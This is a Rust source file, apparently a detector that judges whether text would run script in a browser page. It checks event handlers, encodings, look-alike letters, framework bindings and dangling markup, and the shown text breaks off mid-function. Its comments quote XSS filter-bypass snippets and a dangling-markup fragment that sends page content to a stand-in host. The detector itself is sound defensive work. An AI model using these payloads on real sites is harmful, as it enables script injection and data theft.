//! Reads a text as a browser would: tags, attributes, addresses, styles and scripts.
use super::{
    code::{self, Kind},
    effort,
};
use memchr::{memchr, memchr_iter, memchr2, memchr2_iter, memmem, memrchr_iter};
use std::{
    borrow::Cow,
    cell::{LazyCell, OnceCell},
    mem,
};

/// Names of attributes with a script in them, without the `on` before them.
const EVENTS: &str = " abort activate afterprint afterscriptexecute afterupdate animationcancel animationend animationiteration animationstart appinstalled \
    auxclick beforeactivate beforecopy beforecut beforedeactivate beforeeditfocus beforeinput beforeinstallprompt beforematch beforepaste \
    beforeprint beforescriptexecute beforetoggle beforeunload beforeupdate beforexrselect begin blur bounce cancel canplay canplaythrough \
    cellchange change click close command contentvisibilityautostatechange contextlost contextmenu contextrestored controlselect copy \
    cuechange cut dataavailable datasetchanged datasetcomplete dblclick deactivate devicelight devicemotion deviceorientation \
    deviceorientationabsolute drag dragdrop dragend dragenter dragexit dragleave dragover dragstart drop durationchange emptied encrypted end \
    ended error errorupdate filterchange finish focus focusin focusout formchange formdata forminput fullscreenchange fullscreenerror \
    gamepadconnected gamepaddisconnected gesturechange gestureend gesturestart gotpointercapture hashchange help input interest invalid \
    keydown keypress keyup languagechange layoutcomplete load loadeddata loadedmetadata loadend loadstart locationchange losecapture \
    loseinterest lostpointercapture mediacomplete mediaerror message messageerror mousedown mouseenter mouseleave mousemove mouseout mouseover \
    mouseup mousewheel move moveend movestart mozfullscreenchange mozfullscreenerror mozorientationchange offline online orientationchange \
    outofsync pagehide pagereveal pageshow pageswap paste pause play playing pointercancel pointerdown pointerenter pointerleave pointermove \
    pointerout pointerover pointerrawupdate pointerup popstate progress promptaction promptdismiss propertychange ratechange readystatechange \
    redo rejectionhandled repeat reset resize resizeend resizestart resume reverse rowdelete rowenter rowexit rowinserted rowsdelete rowsenter \
    rowsinserted scroll scrollend scrollsnapchange scrollsnapchanging search securitypolicyviolation seek seeked seeking select \
    selectionchange selectstart show slotchange snapchanged snapchanging stalled start stop storage submit suspend syncrestored timeerror \
    timeupdate toggle touchcancel touchend touchforcechange touchmove touchstart trackchange transitioncancel transitionend transitionrun \
    transitionstart undo unhandledrejection unload urlflip userproximity validationstatuschange volumechange waiting waitingforkey \
    webkitanimationend webkitanimationiteration webkitanimationstart webkitcurrentplaybacktargetiswirelesschanged webkitfullscreenchange \
    webkitfullscreenerror webkitmouseforcechanged webkitmouseforcedown webkitmouseforceup webkitmouseforcewillbegin \
    webkitplaybacktargetavailabilitychanged webkitpresentationmodechanged webkittransitionend webkitwillrevealbottom wheel zoom ";

/// Whether something can happen in a page that has this name, without its "on".
fn is_known(event: &[u8]) -> bool {
    event.len() < 40 && memmem::find(EVENTS.as_bytes(), &[b" ", event, b" "].concat().to_ascii_lowercase()).is_some()
}

/// Whether this is the name of a handler: onload
pub(super) fn is_event(name: &[u8]) -> bool {
    name.strip_prefix(b"on").is_some_and(is_known)
}

/// Whether the whole text is a script that nobody writes for anything else, also with blanks that only browsers take for some.
pub fn is_short_script(s: &[u8]) -> bool {
    code::is_script(s) || with_plain_blanks(s).is_some_and(|text| code::is_script(&text))
}

/// Whether a page with `s` in it would run something that comes from `s`.
pub fn runs(s: &[u8]) -> bool {
    // Letters of seven bits, which old browsers read as <script>
    if memmem::find(s, b"\xbcscript").is_some() {
        return true;
    }
    let mut left = 2;
    let mut text = Cow::Borrowed(s);
    // Some programs read %25%36%66 twice.
    loop {
        if in_page(&text) {
            return true;
        }
        match without_percent(&text) {
            Some(plain) if left > 0 => text = Cow::Owned(plain),
            _ => return false,
        }
        left -= 1;
    }
}

/// Whether that is so without a doubt: a tag, an event or an address that runs something. A piece of a script alone may be anything.
pub fn surely_runs(s: &[u8]) -> bool {
    let s = simple(s);
    has_tag(&s, true)
        || memchr2_iter(b'<', b'"', &s).chain(memchr_iter(b'\'', &s)).next().is_some() && handles_event(&s)
        || in_address(&s, 1)
        || code::goes_on(&s)
        || memchr(b'<', &s).is_some() && !is_whole(&s) && (takes_fields(&s) || says_too_much(&s))
        || code::is_riddle(&s)
}

/// Whether a tag says in an attribute what no editor writes: code in the name of the attribute (Vue), that the tag is a script, a page of another
/// server in this one, a button that sends the form there, or an address in quotes that do not end, so that what follows on the page goes to that
/// server: `<img src='//example.com?`
fn says_too_much(s: &[u8]) -> bool {
    let leads_away = |value: &[u8]| {
        let starts = |front: &str| value.get(..front.len()).is_some_and(|start| start.eq_ignore_ascii_case(front.as_bytes()));
        starts("//") || starts("http://") || starts("https://")
    };
    let is = |word: &[u8], names: &[&str]| names.iter().any(|name| word.eq_ignore_ascii_case(name.as_bytes()));
    effort::tries(memchr_iter(b'<', s)).any(|at| {
        let tag = &s[at + 1..];
        let name = &tag[..tag.iter().take_while(|c| c.is_ascii_alphanumeric()).count()];
        let (mut rest, mut is_page, mut away) = (&tag[name.len()..], false, false);
        if !name.first().is_some_and(u8::is_ascii_alphabetic) {
            return false;
        }
        loop {
            rest = &rest[rest.iter().take_while(|c| c.is_ascii_whitespace() || **c == b'/').count()..];
            let length = rest.iter().position(|c| c.is_ascii_whitespace() || matches!(c, b'=' | b'>' | b'<')).unwrap_or(rest.len());
            // A tag without an end goes on in all tags behind it, and each of them is read by itself: <a href=<a href=<a
            if length == 0 || effort::spend(32 + length / 8) {
                // <object type=text/html><param name=url value=https://example.com>
                return is_page && (away || rest.get(..256).unwrap_or(rest).windows(3).any(|part| part == b"://"));
            }
            let (attribute, behind) = rest.split_at(length);
            rest = behind;
            let is_bound = [":[", "@[", "#[", "v-on:[", "v-bind:[", "v-slot:["].iter().any(|front| attribute.starts_with(front.as_bytes()));
            if is_bound && attribute.ends_with(b"]") && attribute.contains(&b'(') && attribute.contains(&b')') {
                return true;
            }
            // Random signs are no tag.
            if !attribute.iter().all(|c| c.is_ascii_alphanumeric() || b"-_:.@#[]()$*".contains(c)) {
                return false;
            }
            let Some(value) = behind.trim_ascii_start().strip_prefix(b"=").map(<[u8]>::trim_ascii_start) else { continue };
            let (value, end, is_closed) = match value {
                [quote @ (b'"' | b'\''), value @ ..] => {
                    let end = memchr(*quote, value);
                    effort::spend(end.unwrap_or(value.len()) / 64);
                    (value, end.unwrap_or(value.len()), end.is_some())
                }
                _ => (value, value.iter().position(|c| c.is_ascii_whitespace() || *c == b'>').unwrap_or(value.len()), true),
            };
            let inside = &value[..end];
            rest = &value[(end + 1).min(value.len())..];
            // A tag that ends right behind a value without quotes: <a b=c>
            if value.get(end) == Some(&b'>') {
                rest = &value[end..];
            }
            let goes_away = leads_away(inside);
            let address = &inside[..inside.iter().position(|c| c.is_ascii_whitespace() || matches!(c, b'<' | b'>')).unwrap_or(end)];
            let is_cut = !is_closed || address.len() < inside.len();
            if goes_away && (is_cut && matches!(address.last(), Some(b'?' | b'=')) || is(attribute, &["formaction"]))
                || !is_closed && is(name, &["base"])
                || is(attribute, &["is", ":is", "v-bind:is"])
                    && is(
                        inside.trim_ascii_start().strip_prefix(b"'").map_or(inside, |word| word.strip_suffix(b"'").unwrap_or(word)),
                        &["script"],
                    )
                || is(name, &["use"]) && is(attribute, &["href", "xlink:href"]) && inside.starts_with(b"//")
                || attribute.len() > 3
                    && is(&attribute[..3], &["ng-"])
                    && (contains(inside, "constructor") || contains(inside, "orderby:") && inside.contains(&b'('))
            {
                return true;
            }
            is_page |= is(name, &["object", "embed"])
                && is(attribute, &["type"])
                && is(inside, &["text/html", "application/xhtml+xml", "text/x-scriptlet"]);
            away |= goes_away;
        }
    })
}

/// With every %41 as the sign that it stands for. Nothing: there is none.
fn without_percent(s: &[u8]) -> Option<Vec<u8>> {
    let digit = |at: usize| s.get(at).and_then(|c| char::from(*c).to_digit(16));
    let is_coded = |at: usize| digit(at + 1).zip(digit(at + 2)).map(|(a, b)| (a * 16 + b) as u8);
    memchr_iter(b'%', s).find(|at| is_coded(*at).is_some())?;
    let mut plain = Vec::with_capacity(s.len());
    let mut at = 0;
    while let Some(&c) = s.get(at) {
        let coded = if c == b'%' { is_coded(at) } else { None };
        plain.push(coded.unwrap_or(c));
        at += if coded.is_some() { 3 } else { 1 };
    }
    Some(plain)
}

fn in_page(s: &[u8]) -> bool {
    let plain = simple(s);
    acts(&plain, 1)
        || code::runs(s, Kind::Page) && !code::is_uncalled(s)
        || with_plain_blanks(s).is_some_and(|text| code::runs(&text, Kind::Page) && !code::is_uncalled(&text))
        || without_marks(&plain).is_some_and(|text| acts(&text, 1))
        || without_tags(&plain)
            .is_some_and(|text| has_tag(&text, false) || handles_event(&text) || code::runs(&text, Kind::Page) && !code::is_uncalled(&text))
}

/// The plain blank or end of a line for one of the many others that a program in a page may have between its words, and how long that one is.
fn plain_blank(s: &[u8]) -> Option<(u8, usize)> {
    match s {
        [0xe2, 0x80, 0xa8 | 0xa9, ..] => Some((b'\n', 3)),
        [0xe2, 0x80, 0x80..=0x8a | 0xaf, ..]
        | [0xe2, 0x81, 0x9f, ..]
        | [0xe3, 0x80, 0x80, ..]
        | [0xe1, 0x9a, 0x80, ..]
        | [0xef, 0xbb, 0xbf, ..] => Some((b' ', 3)),
        [0xc2, 0xa0, ..] => Some((b' ', 2)),
        _ => None,
    }
}

/// With plain blanks for all others. Nothing: there is none.
fn with_plain_blanks(s: &[u8]) -> Option<Vec<u8>> {
    if s.is_ascii() || effort::spend(s.len() / 8) {
        return None;
    }
    let first = (0..s.len()).find(|at| s[*at] >= 0x80 && plain_blank(&s[*at..]).is_some())?;
    let (mut plain, mut at) = (s[..first].to_vec(), first);
    while let Some(&c) = s.get(at) {
        let (sign, length) = plain_blank(&s[at..]).unwrap_or((c, 1));
        plain.push(sign);
        at += length;
    }
    Some(plain)
}

/// A form that sends a password to another server, or one that does not end, so that the next fields of the page belong to it as well.
fn takes_fields(s: &[u8]) -> bool {
    if !contains(s, "<form") {
        return false;
    }
    effort::spend(s.len() / 2);
    let s = s.to_ascii_lowercase();
    let last_password = memmem::rfind_iter(&s, b"password").find(|at| {
        let before = s[..*at].trim_ascii_end();
        let before = before.strip_suffix(b"\"").or(before.strip_suffix(b"'")).unwrap_or(before).trim_ascii_end();
        before.strip_suffix(b"=").is_some_and(|before| before.trim_ascii_end().ends_with(b"type"))
    });
    let last_end = memmem::rfind(&s, b"</form");
    effort::tries(memmem::find_iter(&s, b"<form")).any(|at| {
        let tag = &s[at..memchr(b'>', &s[at..]).map_or(s.len(), |n| at + n)];
        effort::spend(tag.len() / 8);
        let action = memmem::find(tag, b"action").and_then(|n| tag[n + 6..].trim_ascii_start().strip_prefix(b"="));
        let action =
            action.map(|value| &value[value.iter().take_while(|c| c.is_ascii_whitespace() || matches!(c, b'\'' | b'"')).count()..]);
        action.is_some_and(|to| [&b"//"[..], b"http://", b"https://"].iter().any(|front| to.starts_with(front)))
            && (last_end.is_none_or(|end| end < at) || last_password.is_some_and(|password| password > at))
    })
}

/// A tag with a script for one of the libraries that read pages, written without quotes: ng-click=$event.view.alert(1)
fn binds(s: &[u8]) -> bool {
    let Some(tag) = memchr(b'<', s) else { return false };
    effort::tries(memchr_iter(b'=', &s[tag..]).map(|at| tag + at)).any(|at| {
        // A name ends where the value before it does, so nobody has to look further back.
        let name = &s[..at];
        let name = &name[name.iter().rposition(|c| c.is_ascii_whitespace() || b"/='\"<>".contains(c)).map_or(0, |n| n + 1)..];
        let is_bound = [&b"ng-"[..], b"data-ng-", b"x-", b"v-", b"hx-on", b"@"]
            .iter()
            .any(|front| name.len() > front.len() && name[..front.len()].eq_ignore_ascii_case(front));
        if !is_bound {
            return false;
        }
        let value = &s[at + 1..];
        let value = &value[..value.iter().position(|c| c.is_ascii_whitespace() || *c == b'>').unwrap_or(value.len())];
        !matches!(value.first(), Some(b'"' | b'\'')) && {
            effort::spend(value.len());
            code::runs(&with_signs(value), Kind::Page)
        }
    })
}

/// `depth`: how many texts in base64 are opened.
fn acts(s: &[u8], depth: u8) -> bool {
    // +ADw- stands for < in UTF-7.
    has_tag(s, false)
        || handles_event(s)
        || in_address(s, depth)
        || in_style(s)
        || contains(s, "+adw") && contains(s, "utf-7")
        || !is_whole(s) && (takes_fields(s) || binds(s) || says_too_much(s))
}

/// Without the signs that browsers go over within words, and with the plain letters and blanks that programs make of some others:
/// S&#304;CRIPT in small letters is script.
fn simple(s: &[u8]) -> Cow<'_, [u8]> {
    let is_control = |c: &u8| matches!(c, 0..=8 | 0xb | 0xe..=0x1f);
    let may_change = super::first(s, |c| {
        (c < 0x20) & (c != b'\t') & (c != b'\n') & (c != b'\r') & (c != 0xc)
            | (c == 0xc2)
            | (c == 0xc4)
            | (c == 0xc5)
            | (c == 0xe1)
            | (c == 0xe2)
            | (c == 0xe3)
            | (c == 0xef)
    });
    if may_change.is_none() {
        return Cow::Borrowed(s);
    }
    let mut plain = Vec::with_capacity(s.len());
    let mut at = 0;
    while let Some(&c) = s.get(at) {
        let (letter, length) = match &s[at..] {
            [0xc4, 0xb0 | 0xb1, ..] => (b'i', 2),
            [0xc5, 0xbf, ..] => (b's', 2),
            [0xe2, 0x84, 0xaa, ..] => (b'k', 3),
            // The wide letters of Chinese and Japanese texts
            [0xef, 0xbc, wide @ 0x81..=0xbf, ..] => (wide - 0x60, 3),
            [0xef, 0xbd, wide @ 0x80..=0x9e, ..] => (wide - 0x20, 3),
            _ if is_control(&c) => {
                at += 1;
                continue;
            }
            other => plain_blank(other).unwrap_or((c, 1)),
        };
        plain.push(letter);
        at += length;
    }
    Cow::Owned(plain)
}

/// Without comments and the marks of plain text in XML: javas<!-- -->cript, <![CDATA[<]]>script
fn without_marks(s: &[u8]) -> Option<Vec<u8>> {
    memmem::find(s, b"<!")?;
    let mut left = Vec::with_capacity(s.len());
    let mut rest = s;
    let mut closes = true;
    while !rest.is_empty() {
        if rest.starts_with(b"<!--") {
            let end = if closes { memmem::find(rest, b"-->") } else { None };
            closes = end.is_some();
            rest = &rest[end.map_or(4, |n| n + 3)..];
        } else if rest.len() >= 9 && rest[..9].eq_ignore_ascii_case(b"<![CDATA[") {
            rest = &rest[9..];
        } else if rest.starts_with(b"]]>") {
            rest = &rest[3..];
        } else {
            left.push(rest[0]);
            rest = &rest[1..];
        }
    }
    Some(left)
}

/// What is left when a program takes the tags out: o<x>nload becomes onload, and <</b>script> becomes <script>.
fn without_tags(s: &[u8]) -> Option<Vec<u8>> {
    let mut left = Vec::with_capacity(s.len());
    let mut open = None;
    for c in s {
        match (c, open) {
            (b'<', _) => open = Some(left.len()),
            (b'>', Some(start)) => {
                // Only the inner one: what is around it is what the program lets through.
                left.truncate(start);
                open = None;
                continue;
            }
            _ => {}
        }
        left.push(*c);
    }
    (left.len() < s.len()).then_some(left)
}

/// A tag that brings a script, another page or a style with it.
///
/// `is_strict`: only one that brings a script counts, and not the names of tags in a list or in a language of somebody's own.
fn has_tag(s: &[u8], is_strict: bool) -> bool {
    // A whole page has styles, frames and a head of its own. In a piece of one somebody has put them.
    let is_whole = is_whole(s);
    let is_drawing = is_drawing(s);
    let has_data = contains(s, "datasrc") || contains(s, "dataformatas");
    // Many tags may end at the same sign. So it is known where that is, and how far the values were read for each of the two ways in which the quotes
    // before it can belong together.
    let (mut end, mut from, mut quotes, mut read) = (0, 0, 0, [0; 2]);
    effort::tries(memchr_iter(b'<', s)).any(|at| {
        let rest = &s[at + 1..];
        if let Some(rest) = rest.strip_prefix(b"!") {
            return !is_strict && is_declaration(rest);
        }
        // An end alone does nothing.
        if rest.first() == Some(&b'/') && rest.get(1).is_some_and(u8::is_ascii_alphabetic) {
            return false;
        }
        if at >= end {
            end = at + memchr(b'>', &s[at..]).unwrap_or(s.len() - at);
            (from, quotes, read) = (at, 0, [at; 2]);
        }
        // <x:script, < script and <?import
        let start = at + 1 + rest.iter().take_while(|c| !c.is_ascii_alphanumeric() && !matches!(c, b'<' | b'>')).take(64).count();
        let inside = &s[start..end.max(start)];
        let does_nothing = is_drawing && (is_own_style(&s[start..], inside.len()) || moves_only(inside));
        if !does_nothing && is_active(&s[start..], inside, is_whole, has_data) && (!is_strict || is_script(&s[start..], inside)) {
            return true;
        }
        quotes += memchr_iter(b'"', &s[mem::replace(&mut from, start)..start]).count();
        let read = &mut read[quotes % 2];
        *read = start.max(*read);
        while *read < end {
            let Some(open) = memchr(b'"', &s[*read..end]).map(|n| *read + n + 1) else {
                *read = end;
                break;
            };
            let close = memchr(b'"', &s[open..end]).map_or(end, |n| open + n);
            *read = close + 1;
            let value = &s[open..close];
            if code::runs(value, Kind::Page) && !code::opens_page(value) {
                return true;
            }
        }
        false
    })
}

/// Whether the text is a page from its beginning on, as a program sends it that keeps or shows whole pages.
fn is_whole(s: &[u8]) -> bool {
    let start = s.trim_ascii_start();
    [&b"<!doctype html"[..], b"<html", b"<head", b"<body"]
        .iter()
        .any(|word| start.len() > word.len() && start[..word.len()].eq_ignore_ascii_case(word))
}

/// Whether the text is a drawing (SVG) from its beginning on, as programs for drawing save it.
fn is_drawing(s: &[u8]) -> bool {
    let mut rest = s.trim_ascii_start();
    // <?xml version="1.0"?><!-- Generator: … --><!DOCTYPE svg PUBLIC "…" "…">
    for _ in 0..8 {
        let end: &[u8] = match rest {
            [b'<', b'?', ..] => b"?>",
            [b'<', b'!', b'-', b'-', ..] => b"-->",
            [b'<', b'!', ..] => b">",
            _ => break,
        };
        let Some(at) = memmem::find(rest, end) else { return false };
        rest = rest[at + end.len()..].trim_ascii_start();
    }
    rest.len() > 4 && rest[..4].eq_ignore_ascii_case(b"<svg") && matches!(rest[4], b' ' | b'\t' | b'\r' | b'\n' | b'>')
}

/// Whether `rest` begins with a style that has no other tag in it and fetches nothing: `style>.a{fill:url(#b)}</style>`. Its tag ends at `begin`.
fn is_own_style(rest: &[u8], begin: usize) -> bool {
    if begin < 5 || begin >= rest.len() || !rest[..5].eq_ignore_ascii_case(b"style") || !matches!(rest[5], b'>' | b' ') {
        return false;
    }
    let text = rest[begin + 1..].trim_ascii_start();
    let text = text.strip_prefix(b"<![CDATA[").unwrap_or(text);
    let Some(end) = memchr(b'<', text) else { return false };
    if effort::spend(end / 8) {
        return false;
    }
    // Its own part of the drawing, a file beside it, one that is written here, or a font: @font-face{src:url(…)}
    let own = |at: usize| {
        let address = text[at + 3..end].trim_ascii_start().strip_prefix(b"(").unwrap_or_default().trim_ascii_start();
        let address = address.strip_prefix(b"\"").or_else(|| address.strip_prefix(b"'")).unwrap_or(address);
        let address = &address[..address.iter().position(|c| matches!(c, b')' | b'"' | b'\'' | b',' | b';')).unwrap_or(address.len())];
        address.starts_with(b"data:")
            || text[..at].trim_ascii_end().ends_with(b"src:")
            || !address.starts_with(b"/") && !address.is_empty() && memchr(b':', address).is_none()
    };
    text[end..].len() >= 7
        && text[end..end + 7].eq_ignore_ascii_case(b"</style")
        && !text[..end].contains(&b'\\')
        && memchr2_iter(b'u', b'U', &text[..end])
            .filter(|at| text[*at..end].len() >= 3 && text[*at..at + 3].eq_ignore_ascii_case(b"url"))
            .all(own)
}

/// Whether this is a tag that moves a part of a drawing or changes its colour: `animate attributeName="r" values="1;5"`. An address and what happens
/// on a click could be changed as well.
fn moves_only(inside: &[u8]) -> bool {
    let is = |name: &str| {
        inside.len() > name.len() && inside[..name.len()].eq_ignore_ascii_case(name.as_bytes()) && inside[name.len()].is_ascii_whitespace()
    };
    if !is("animate") && !is("set") || effort::spend(inside.len() / 4) {
        return false;
    }
    let low = inside.to_ascii_lowercase();
    let mut names = memmem::find_iter(&low, b"attributename=").map(|at| &low[at + 14..]);
    let Some([quote @ (b'"' | b'\''), rest @ ..]) = names.next() else { return false };
    let name = &rest[..memchr(*quote, rest).unwrap_or(0)];
    !name.is_empty()
        && name.iter().all(|c| c.is_ascii_lowercase() || *c == b'-')
        && memmem::find_iter(&low, b"on").all(|at| at > 0 && low[at - 1].is_ascii_lowercase())
        && name != b"href"
        && names.next().is_none()
        && !low.contains(&b'&')
        && memmem::find(&low, b"script").is_none()
}

/// Whether the tag whose name begins `rest` brings a script or takes the visitor away, whatever else is in the text.
fn is_script(rest: &[u8], inside: &[u8]) -> bool {
    let is = |word: &str| {
        rest.len() > word.len() && rest[..word.len()].eq_ignore_ascii_case(word.as_bytes()) && !rest[word.len()].is_ascii_alphanumeric()
    };
    is("script")
        || is_split(rest, b"script")
        || is("iframe") && contains(inside, "srcdoc")
        || is("meta") && contains(inside, "refresh")
        || is("set")
        || is("animate")
}

/// Whether the tag whose name begins `rest` does something by itself. `inside`: the same up to its end.
fn is_active(rest: &[u8], inside: &[u8], is_whole: bool, has_data: bool) -> bool {
    let name = &rest[..rest.iter().take(64).take_while(|c| c.is_ascii_alphanumeric() || matches!(c, b':' | b'-' | b'_')).count()];
    let name = name.rsplit(|c| *c == b':').next().unwrap_or(name);
    let is = |names: &[&str]| names.iter().any(|n| name.eq_ignore_ascii_case(n.as_bytes()));
    let has = |words: &[&str]| words.iter().any(|w| !effort::spend(inside.len() / 4) && contains(inside, w));
    if is(&["script"]) && is_data(&inside[6.min(inside.len())..]) {
        return false;
    }
    // <base href="/">
    let is_own = || {
        memmem::find(&inside.to_ascii_lowercase(), b"href=").is_some_and(|at| matches!(inside[at + 5..].trim_ascii_start(), [b'"' | b'\'', b'/', next, ..] | [b'/', next, ..] if !matches!(next, b'/' | b'\\')))
    };
    if is_whole
        && (is(&["style", "link"])
            || is(&["base"]) && is_own()
            || is(&["iframe"]) && !has(&["srcdoc"])
            || is(&["meta"]) && !has(&["refresh", "cookie"]))
        || is(&["iframe"]) && (is_embedded(inside) || is_blank(inside))
    {
        return false;
    }
    is(&[
        "script", "iframe", "frame", "frameset", "object", "embed", "applet", "import", "layer", "ilayer", "isindex", "bgsound", "portal",
        "style", "marquee",
    ]) || is(&["base", "link", "math"]) && has(&["href"])
        || is(&["meta"]) && has(&["http-equiv", "charset"])
        || is(&["set", "animate"]) && has(&["attributename"])
        || is(&["xml"]) && has(&["src"])
        || is(&["use"]) && has(&["data:"])
        || has_data && has(&["datasrc", "dataformatas"])
        || is_split(rest, b"script")
}

/// Whether the attributes of a tag for a script say that it holds data, of which a browser runs nothing and for which it asks no server:
/// `<script type="application/ld+json">`. The first `type` counts.
fn is_data(mut rest: &[u8]) -> bool {
    loop {
        let attribute = rest.trim_ascii_start();
        let (name, value) = attribute.split_at(attribute.iter().take_while(|c| c.is_ascii_alphabetic() || **c == b'-').count());
        let Some([b'=', quote @ (b'"' | b'\''), value @ ..]) = (!name.is_empty() && attribute.len() < rest.len()).then_some(value) else {
            return false;
        };
        let Some(end) = memchr(*quote, value) else { return false };
        if name.eq_ignore_ascii_case(b"type") {
            return [&b"application/ld+json"[..], b"application/json"].iter().any(|kind| value[..end].eq_ignore_ascii_case(kind));
        }
        rest = &value[end + 1..];
    }
}

/// A video or a map as every editor puts it into a text: an address on another server with a path, in quotes, and a size or the right to fill the
/// screen. That page has no way into this one.
fn is_embedded(inside: &[u8]) -> bool {
    effort::spend(8 * inside.len());
    let address = |quote: u8| -> Option<&[u8]> {
        let at = memmem::find(&inside.to_ascii_lowercase(), &[b" src=", &[quote][..]].concat())? + 6;
        inside[at..].split(|c| *c == quote).next()
    };
    let Some(address) = address(b'"').or_else(|| address(b'\'')) else { return false };
    let path = address.strip_prefix(b"https:").unwrap_or(address).strip_prefix(b"//");
    path.and_then(|rest| rest.splitn(2, |c| *c == b'/').nth(1)).is_some_and(|path| !path.is_empty())
        && ["width", "height", "allowfullscreen"].iter().any(|word| contains(inside, word))
        && !["srcdoc", "opacity", "fixed", "z-index", "100vh", "<"].iter().any(|word| contains(inside, word))
}

/// A frame with nothing in it, as the scripts of advertisers add them: `iframe name="a" src="about:blank" style="display:none"`. Everything has to be
/// known, because any other attribute could bring a page or a script.
fn is_blank(inside: &[u8]) -> bool {
    const KNOWN: [&str; 21] = [
        "id",
        "name",
        "class",
        "title",
        "style",
        "width",
        "height",
        "border",
        "frameborder",
        "scrolling",
        "marginwidth",
        "marginheight",
        "hspace",
        "vspace",
        "topmargin",
        "leftmargin",
        "allowfullscreen",
        "allowtransparency",
        "loading",
        "role",
        "tabindex",
    ];
    let mut rest = &inside[6..];
    loop {
        let attribute = rest.trim_ascii_start();
        if attribute.is_empty() {
            return true;
        }
        let length = attribute.iter().take_while(|c| c.is_ascii_alphabetic()).count();
        let (name, value) = attribute.split_at(length);
        let is = |known: &str| name.eq_ignore_ascii_case(known.as_bytes());
        if attribute.len() == rest.len() || !is("src") && !KNOWN.iter().any(|known| is(known)) {
            return false;
        }
        rest = match value {
            [b'=', quote @ (b'"' | b'\''), value @ ..] => {
                let Some(end) = memchr(*quote, value) else { return false };
                if is("src") && !value[..end].is_empty() && !value[..end].eq_ignore_ascii_case(b"about:blank") {
                    return false;
                }
                &value[end + 1..]
            }
            [b'=', ..] => return false,
            _ => value,
        };
    }
}

/// `s`: begins with this word, and there are signs between its letters: s/cript, scr\ipt
fn is_split(s: &[u8], word: &[u8]) -> bool {
    let mut left = word;
    for c in s.iter().take(64) {
        match left.first() {
            None => return true,
            Some(next) if c.eq_ignore_ascii_case(next) => left = &left[1..],
            Some(_) if c.is_ascii_alphanumeric() || matches!(c, b'<' | b'>' | b'_') => return false,
            Some(_) => {}
        }
    }
    left.is_empty()
}

/// Whether `word`, in small letters, stands in `s`.
fn contains(s: &[u8], word: &str) -> bool {
    let word = word.as_bytes();
    memchr2_iter(word[0], word[0].to_ascii_uppercase(), s)
        .any(|at| s.len() - at >= word.len() && s[at..at + word.len()].eq_ignore_ascii_case(word))
}

/// What follows `<!`: something that brings files with it, or that a server works out.
fn is_declaration(rest: &[u8]) -> bool {
    let begins = |word: &[u8]| rest.len() >= word.len() && rest[..word.len()].eq_ignore_ascii_case(word);
    // Its own names stand in [ and ], before the end of the declaration.
    let inside = || &rest[..memchr(b'>', rest).unwrap_or(rest.len())];
    begins(b"--#")
        || begins(b"entity")
        || begins(b"doctype")
            && !effort::spend(inside().len())
            && (memchr(b'[', inside()).is_some()
                || match fetches(inside()) {
                    Some(is_known) => !is_known,
                    None => contains(inside(), "system"),
                })
}

/// Whether all addresses in a declaration belong to those who publish the well-known formats. Nothing: there is no address.
fn fetches(s: &[u8]) -> Option<bool> {
    const PUBLISHERS: [&str; 19] = [
        "www.w3.org",
        "www.apple.com",
        "xml.cxml.org",
        "www.oasis-open.org",
        "docbook.org",
        "www.docbook.org",
        "java.sun.com",
        "hibernate.org",
        "www.hibernate.org",
        "hibernate.sourceforge.net",
        "mybatis.org",
        "struts.apache.org",
        "www.springframework.org",
        "dtd.nlm.nih.gov",
        "jats.nlm.nih.gov",
        "www.ncbi.nlm.nih.gov",
        "www.openmobilealliance.org",
        "www.wapforum.org",
        "www.musicxml.org",
    ];
    let mut all = memmem::find_iter(s, b"://").map(|at| {
        let host = &s[at + 3..];
        let is_web = s[..at].to_ascii_lowercase().ends_with(b"http") || s[..at].to_ascii_lowercase().ends_with(b"https");
        is_web && PUBLISHERS.iter().any(|known| host.strip_prefix(known.as_bytes()).is_some_and(|rest| rest.starts_with(b"/")))
    });
    let first = all.next()?;
    Some(first && all.all(|is_known| is_known))
}

/// Whether a link, a button or a form lies over the whole window, so that every click of a visitor goes there.
pub fn covers(s: &[u8]) -> bool {
    let is_whole = is_whole(s);
    // Each frame asks whether a form comes behind it, so the last one is found once.
    let form =
        LazyCell::new(|| memrchr_iter(b'<', s).find(|at| s.get(at + 1..at + 5).is_some_and(|name| name.eq_ignore_ascii_case(b"form"))));
    let mut at = 0;
    while let Some(n) = memchr(b'<', &s[at..]) {
        at += n + 1;
        let name = &s[at..at + s[at..].iter().take(8).take_while(|c| c.is_ascii_alphabetic()).count()];
        let is_target = [&b"a"[..], b"form", b"button", b"input", b"area"].iter().any(|known| name.eq_ignore_ascii_case(known));
        let is_frame = [&b"div"[..], b"dialog", b"section", b"main"].iter().any(|known| name.eq_ignore_ascii_case(known));
        if !is_target && !(is_frame && !is_whole && form.is_some_and(|form| form >= at)) {
            continue;
        }
        // To the end of the tag, which is none in the quotes of a value.
        let (mut quote, mut last) = (0, 0);
        let end = s[at..].iter().position(|c| {
            match c {
                b'"' | b'\'' if quote == 0 && last == b'=' => quote = *c,
                c if *c == quote => quote = 0,
                b'>' if quote == 0 => return true,
                _ => {}
            }
            last = if c.is_ascii_whitespace() { last } else { *c };
            false
        });
        let inside = &s[at..end.map_or(s.len(), |n| at + n)];
        at += inside.len();
        if !contains(inside, "fixed") {
            continue;
        }
        let style: Vec<u8> = inside.iter().filter(|c| !c.is_ascii_whitespace()).map(u8::to_ascii_lowercase).collect();
        let has = |word: &str| memmem::find(&style, word.as_bytes()).is_some();
        let is_wide = has("width:100%") || has("width:100vw") || has("left:0") && has("right:0");
        let is_high = has("height:100%") || has("height:100vh") || has("top:0") && has("bottom:0");
        if has("position:fixed") && (is_wide && is_high || has("inset:0")) {
            return true;
        }
    }
    false
}

/// An attribute such as onload, in a tag or behind the end of a text in quotes.
fn handles_event(s: &[u8]) -> bool {
    let is_there = memchr(b'=', s).is_some() && super::has_pair(s, |a, b| (a | 0x20 == b'o') & (b | 0x20 == b'n'));
    if !is_there {
        return false;
    }
    let markup = s.iter().position(|c| matches!(c, b'<' | b'"' | b'\'' | b'`'));
    let (first_tag, end, last_throw) = (memchr2(b'<', b'>', s), OnceCell::new(), OnceCell::new());
    let throws = |value: &[u8]| {
        let last = last_throw.get_or_init(|| s.windows(5).rposition(|word| word.eq_ignore_ascii_case(b"throw")));
        last.is_some_and(|last| last + value.len() >= s.len())
    };
    effort::tries(memchr2_iter(b'o', b'O', s)).any(|at| {
        if !matches!(s.get(at + 1), Some(b'n' | b'N'))
            || at > 0 && (s[at - 1].is_ascii_alphanumeric() || matches!(s[at - 1], b'_' | b'-' | b'.' | b'$'))
        {
            return false;
        }
        let word = &s[at + 2..];
